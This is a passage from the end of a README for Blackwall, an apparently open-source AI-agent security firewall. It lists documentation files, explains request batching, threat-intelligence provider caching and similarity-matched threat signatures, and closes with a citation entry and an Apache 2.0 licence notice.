| **[LIVE_CYBENCH_CLOUD_TRACE_EVAL_GUIDE.md](LIVE_CYBENCH_CLOUD_TRACE_EVAL_GUIDE.md)** | Live evaluation & Google Cloud Trace guide (100% GCP Vertex AI Mode) |
| **[docs/evaluation_guide.md](docs/evaluation_guide.md)** | Cloud-Native Pytest Suite vs. ADK agents-cli Evalset Layer comparison |
| **[docs/ci_evaluation_stage_template.md](docs/ci_evaluation_stage_template.md)** | Production CI/CD stage integration template and Google Cloud WIF setup |
| **[docs/graph_export_tools_guide.md](docs/graph_export_tools_guide.md)** | Attack graph export and visualization guide (NetworkX, Gephi, Cytoscape.js) |
| **[docs/helper_functions.md](docs/helper_functions.md)** | Catalog of centralized validation helpers, utilities, and date/UUID formatters |
| **[docs/adr/0005-rust-native-acceleration-hotpaths.md](docs/adr/0005-rust-native-acceleration-hotpaths.md)** | ADR 0005: Non-Greedy Rust Native Acceleration for Latency-Critical Interception Hot Paths |
| **[KNOWN_ISSUES.md](KNOWN_ISSUES.md)** | Known issues and performance workarounds |
| **[AGENTS.md](AGENTS.md)** | Supreme Agent Constitution, architectural invariants, and workspace rules |
| **[.kiro/specs/blackwall-rust-acceleration/](.kiro/specs/blackwall-rust-acceleration/)** | Technical design, requirements, and tasks for Native Rust Acceleration Subsystem |
| **[.kiro/specs/](.kiro/specs/)** | Complete technical specifications (requirements, designs, tasks) for all subsystems |

---

## 💡 Key Architectural Insights

- **Why Batching Works Against 600 RPM Attacks:** Adversarial agents running in parallel can generate 600+ RPM, while LLM provider quotas often enforce a 300 RPM ceiling. Blackwall's `InterceptionQueue` suspends incoming callbacks and flushes batches of up to 5 events (or 100ms timeout) in a single Gemini Interactions API call, yielding up to 1,500 operations/minute capacity.
- **High-Capacity Threat Intelligence & Multi-Provider Cascade:**
  - **AlienVault OTX:** 10,000 requests/hour (~166 RPM) at $0/month (replacing the legacy 4 RPM VirusTotal bottleneck).
  - **Supplementary Providers (AbuseIPDB & abuse.ch):** Dedicated IP confidence scoring via AbuseIPDB and free malware family attribution via abuse.ch (ThreatFox, URLhaus, MalwareBazaar).
  - **Multi-Provider Orchestrator:** Cache-first cascade routing with multi-source risk score aggregation and scoped SQLite persistence.
  - **Fast-Path SQLite Cache:** Sub-millisecond (<1ms) lookups for known indicators, preventing repeated external network latency.
  - **3-State Circuit Breaker:** Proactive failure isolation with 3-probe HALF-OPEN recovery and 3.0s timeout safeguards.
  - **Harpoon Companion Bridge:** Optional alternative primary provider via `BW_THREAT_INTEL_PRIMARY=harpoon|harpoon-otx`. No VirusTotal client ships in `src/blackwall/threat_intel/`.
- **Why Threat Signatures Enable 100x+ Speedup:** Novel attacks require external intelligence lookups and LLM evaluation (~1,010ms). Once blocked, Blackwall writes a normalized vector signature to local SQLite. Future variants match via cosine similarity in ~7.0ms—a **144x speedup** with zero LLM inference.

---

## 📖 Citation & Reference

```bibtex
@software{blackwall2026,
  author = {Aaron, J. and Contributors},
  title = {Blackwall: Autonomous Agentic Security Firewall},
  year = {2026},
  url = {https://github.com/JAaron93/Blackwall},
  note = {Hybrid Structural-Semantic Gating and Self-Learning Threat Signatures}
}
```

---

## 📄 License

Blackwall is open-source software licensed under the [Apache License, Version 2.0](LICENSE).
